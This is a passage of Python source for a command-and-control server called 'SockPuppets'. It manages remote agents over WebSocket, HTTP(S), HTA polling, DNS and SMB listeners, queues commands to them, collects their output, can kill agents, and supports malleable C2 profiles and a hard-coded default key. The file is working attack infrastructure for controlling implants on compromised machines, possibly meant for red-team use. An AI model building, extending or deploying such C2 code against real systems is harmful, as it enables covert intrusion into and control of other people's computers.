                        self.end_headers()
                        self.wfile.write(self._encode_response(encrypted))

                    elif msg_type == 'response':
                        agent_id = data.get('agent_id', '')
                        if agent_id in server_ref.agents:
                            agent = server_ref.agents[agent_id]
                            agent.last_seen = datetime.now()
                            output = data.get('output', '')
                            command_id = data.get('command_id', '')
                            if command_id and command_id in agent.pending_commands:
                                future = agent.pending_commands.pop(command_id)
                                if not future.done():
                                    future.get_loop().call_soon_threadsafe(future.set_result, output)
                            else:
                                agent.response_queue._loop.call_soon_threadsafe(
                                    agent.response_queue.put_nowait, output
                                )
                            agent.pending_results.append({
                                'command': data.get('command', ''),
                                'output': output,
                                'timestamp': data.get('timestamp', ''),
                                'received_at': datetime.now().isoformat()
                            })

                        self.send_response(200)
                        self.send_header('Content-Type', 'text/plain')
                        self.end_headers()
                        self.wfile.write(b'ok')

                    else:
                        self.send_response(200)
                        self.end_headers()

                except Exception as e:
                    logger.error(f"HTA handler error: {e}")
                    self.send_error(500)

        return HTAHandler

    def _start_hta_server(self, host: str, port: int):
        """Start HTTP polling server for HTA agents in a background thread"""
        handler_class = self._make_hta_handler()
        try:
            httpd = HTTPServer((host, port), handler_class)
            logger.info(f"HTA polling endpoint started on {host}:{port}/hta")
            httpd.serve_forever()
        except Exception as e:
            logger.warning(f"Could not start HTA polling endpoint on port {port}: {e}")

    # ──────────────────────────────────────────────
    # Listener Management
    # ──────────────────────────────────────────────

    async def start_ws_listener(self, host: str = '0.0.0.0', port: int = 8443):
        """Start WebSocket listener"""
        listener_name = f"ws_{port}"
        if listener_name in self.listeners:
            logger.warning(f"WebSocket listener already running on port {port}")
            return

        logger.info(f"Starting WebSocket listener on {host}:{port}")
        server = await websockets.serve(self.handle_agent, host, port, max_size=10485760)

        self.listeners[listener_name] = {
            'type': 'websocket',
            'host': host,
            'port': port,
            'server': server,
            'started_at': datetime.now().isoformat()
        }
        logger.info(f"WebSocket listener started on {host}:{port}")
        self.events.emit({"event": "listener_started", "listener_type": "websocket", "host": host, "port": port})

    async def start_http_listener(self, host: str = '0.0.0.0', port: int = 8080):
        """Start HTTP listener"""
        if web is None:
            raise ImportError("aiohttp is required for HTTP listeners. Install with: pip install aiohttp")

        listener_name = f"http_{port}"
        if listener_name in self.listeners:
            logger.warning(f"HTTP listener already running on port {port}")
            return

        app = self._create_http_app()
        runner = web.AppRunner(app, access_log=None)
        await runner.setup()
        try:
            site = web.TCPSite(runner, host, port)
            await site.start()
        except Exception:
            await runner.cleanup()
            raise

        self.listeners[listener_name] = {
            'type': 'http',
            'host': host,
            'port': port,
            'runner': runner,
            'site': site,
            'started_at': datetime.now().isoformat()
        }
        logger.info(f"HTTP listener started on {host}:{port}")
        self.events.emit({"event": "listener_started", "listener_type": "http", "host": host, "port": port})

    async def start_https_listener(self, host: str = '0.0.0.0', port: int = 443,
                                    cert_path: Optional[str] = None, key_path: Optional[str] = None):
        """Start HTTPS listener"""
        if web is None:
            raise ImportError("aiohttp is required for HTTPS listeners. Install with: pip install aiohttp")

        listener_name = f"https_{port}"
        if listener_name in self.listeners:
            logger.warning(f"HTTPS listener already running on port {port}")
            return

        ssl_ctx = self._get_ssl_context(cert_path, key_path)
        if ssl_ctx is None:
            raise RuntimeError("Failed to create SSL context")

        app = self._create_http_app()
        runner = web.AppRunner(app, access_log=None)
        await runner.setup()
        try:
            site = web.TCPSite(runner, host, port, ssl_context=ssl_ctx)
            await site.start()
        except Exception:
            await runner.cleanup()
            raise

        self.listeners[listener_name] = {
            'type': 'https',
            'host': host,
            'port': port,
            'runner': runner,
            'site': site,
            'ssl_context': ssl_ctx,
            'started_at': datetime.now().isoformat()
        }
        logger.info(f"HTTPS listener started on {host}:{port}")
        self.events.emit({"event": "listener_started", "listener_type": "https", "host": host, "port": port})

    async def stop_listener(self, listener_type: Optional[str] = None):
        """Stop listener(s). If type is None, stop all."""
        to_remove = []
        for name, info in self.listeners.items():
            if listener_type is None or info['type'] == listener_type:
                try:
                    if info['type'] == 'websocket':
                        info['server'].close()
                        await info['server'].wait_closed()
                    elif 'runner' in info:
                        await info['runner'].cleanup()
                    elif 'server' in info:
                        srv = info['server']
                        if hasattr(srv, 'stop'):
                            srv.stop()
                        elif hasattr(srv, 'close'):
                            srv.close()
                        if hasattr(srv, 'wait_closed'):
                            await srv.wait_closed()
                    logger.info(f"Stopped {info['type'].upper()} listener on port {info['port']}")
                except Exception as e:
                    logger.error(f"Error stopping listener {name}: {e}")
                to_remove.append(name)

        for name in to_remove:
            del self.listeners[name]
        if not to_remove:
            return "No matching listeners"
        return f"Stopped {len(to_remove)} listener(s)"

    def get_listeners(self) -> list:
        """Get list of active listeners"""
        result = []
        for name, info in self.listeners.items():
            result.append({
                'name': name,
                'type': info['type'],
                'host': info['host'],
                'port': info['port'],
                'started_at': info['started_at']
            })
        return result

    async def start(self, host: str = '0.0.0.0', port: int = 8443):
        """Start the server (WebSocket listener, backward compatible)"""
        await self.start_ws_listener(host, port)
        await asyncio.Future()  # Run forever

    def handle_blob(self, blob: bytes, peer: str, transport: str) -> bytes:
        text = blob.decode('utf-8', errors='replace')
        if text.startswith('EPH1.'):
            from crypto.handshake import ServerIdentity, open_wire
            if not hasattr(self, 'identity'):
                self.identity = ServerIdentity.load()
            keys = [a.session_key for a in self.agents.values() if getattr(a, 'session_key', None)]
            wire = open_wire(self.identity, text, keys)
            data = json.loads(wire.plaintext)
        else:
            decrypted, key_used = self.try_decrypt(text)
            data = json.loads(decrypted)
            wire = None
        msg_type = data.get('type', '')
        if msg_type == 'register':
            agent_id = str(uuid.uuid4())[:8]
            metadata = data.get('metadata', {})
            metadata['ip'] = peer or 'Unknown'
            self.register_agent_common(agent_id, metadata, transport)
            response = {'type': 'registered', 'agent_id': agent_id, 'status': 'success'}
        elif msg_type == 'checkin' and data.get('agent_id') in self.agents:
            agent_id = data['agent_id']
            agent = self.agents[agent_id]
            agent.last_seen = datetime.now()
            self.events.emit({"event": "agent_checkin", "agent_id": agent_id, "transport": transport})
            for result in data.get('results') or []:
                agent.pending_results.append({
                    'command': result.get('command', ''),
                    'output': result.get('output', ''),
                    'timestamp': result.get('timestamp', ''),
                    'received_at': datetime.now().isoformat(),
                })
            commands = []
            while not agent.command_queue.empty():
                try:
                    cmd = agent.command_queue.get_nowait()
                    commands.append(cmd if isinstance(cmd, dict) else {'type': 'command', 'command': cmd})
                except asyncio.QueueEmpty:
                    break
            response = {'type': 'commands', 'commands': commands} if commands else {'type': 'no_commands'}
            if getattr(agent, 'pending_kill', False) and any(c.get('command') == '__kill' for c in commands):
                self._cleanup_agent_socks(agent)
                del self.agents[agent_id]
                self.events.emit({"event": "agent_killed", "agent_id": agent_id})
        else:
            response = {'type': 'error', 'status': 'bad_type'}
            agent_id = data.get('agent_id')
        payload = json.dumps(response, separators=(',', ':'))
        if wire:
            reply = wire.seal(payload)
            if agent_id in self.agents and wire.session_key:
                self.agents[agent_id].session_key = wire.session_key
                self.agents[agent_id].encryption_key = wire.session_key
        else:
            reply = self.simple_encrypt(payload, key_used)
        return reply.encode()

    def _seal_reply(self, response, key, wire, agent_id):
        payload = json.dumps(response)
        if wire is not None:
            sealed = wire.seal(payload)
            if wire.session_key and agent_id and agent_id in self.agents:
                self.agents[agent_id].session_key = wire.session_key
                self.agents[agent_id].encryption_key = wire.session_key
            return sealed, (wire.session_key or key)
        return self.simple_encrypt(payload, key), key

    async def start_dns_listener(self, host: str = '0.0.0.0', port: int = 5353):
        from transports.dns import DNSServer
        name = f'dns_{port}'
        if name in self.listeners:
            return
        server = DNSServer(host, port, lambda payload, kind: self.handle_blob(payload, host, 'dns'))
        server.start()
        self.listeners[name] = {'type': 'dns', 'host': host, 'port': port, 'server': server, 'started_at': datetime.now().isoformat()}
        logger.info(f"DNS listener started on {host}:{port}")
        self.events.emit({"event": "listener_started", "listener_type": "dns", "host": host, "port": port})

    async def start_smb_listener(self, host: str = '0.0.0.0', port: int = 4455):
        from transports.smb import SMBServer
        name = f'smb_{port}'
        if name in self.listeners:
            return
        server = SMBServer(host, port, lambda payload, kind: self.handle_blob(payload, host, 'smb'))
        server.start()
        self.listeners[name] = {'type': 'smb', 'host': host, 'port': port, 'server': server, 'started_at': datetime.now().isoformat()}
        logger.info(f"SMB listener started on {host}:{port}")
        self.events.emit({"event": "listener_started", "listener_type": "smb", "host": host, "port": port})


# Global server instance
server_instance = None

def get_server_instance():
    """Get or create server instance"""
    global server_instance
    if server_instance is None:
        server_instance = SockPuppetsServer()
    return server_instance


async def start_server(host: str = '0.0.0.0', port: int = 8443, encryption_key: str = 'SOCKPUPPETS_KEY_2026',
                       use_ssl: bool = False, cert_file: str = None, key_file: str = None, profile: str = 'default'):
    """Start the server"""
    global server_instance
    server_instance = SockPuppetsServer(encryption_key)
    # Load malleable C2 profile if specified
    if profile and profile != 'default' and _HAS_PROFILES:
        try:
            server_instance.profile = ProfileParser.load(profile)
            server_instance.profile_name = profile
            logger.info(f"Loaded C2 profile: {profile} ({server_instance.profile.description})")
        except Exception as e:
            logger.warning(f"Failed to load profile '{profile}': {e}")
    await server_instance.start(host, port)


if __name__ == '__main__':
    import argparse
    parser = argparse.ArgumentParser(description='SockPuppets Server')
    parser.add_argument('--host', default='0.0.0.0', help='Host to bind to')
    parser.add_argument('--port', type=int, default=8443, help='Port to bind to')
    parser.add_argument('--key', default='SOCKPUPPETS_KEY_2026', help='Encryption key')
    parser.add_argument('--ssl', action='store_true', help='Enable WSS (TLS) mode')
    parser.add_argument('--cert', type=str, help='Path to SSL certificate file')
    parser.add_argument('--cert-key', type=str, help='Path to SSL private key file')
    parser.add_argument('--profile', type=str, default='default', help='Malleable C2 profile name (default: default)')
    args = parser.parse_args()

    asyncio.run(start_server(args.host, args.port, args.key, args.ssl, args.cert, getattr(args, 'cert_key', None), args.profile))
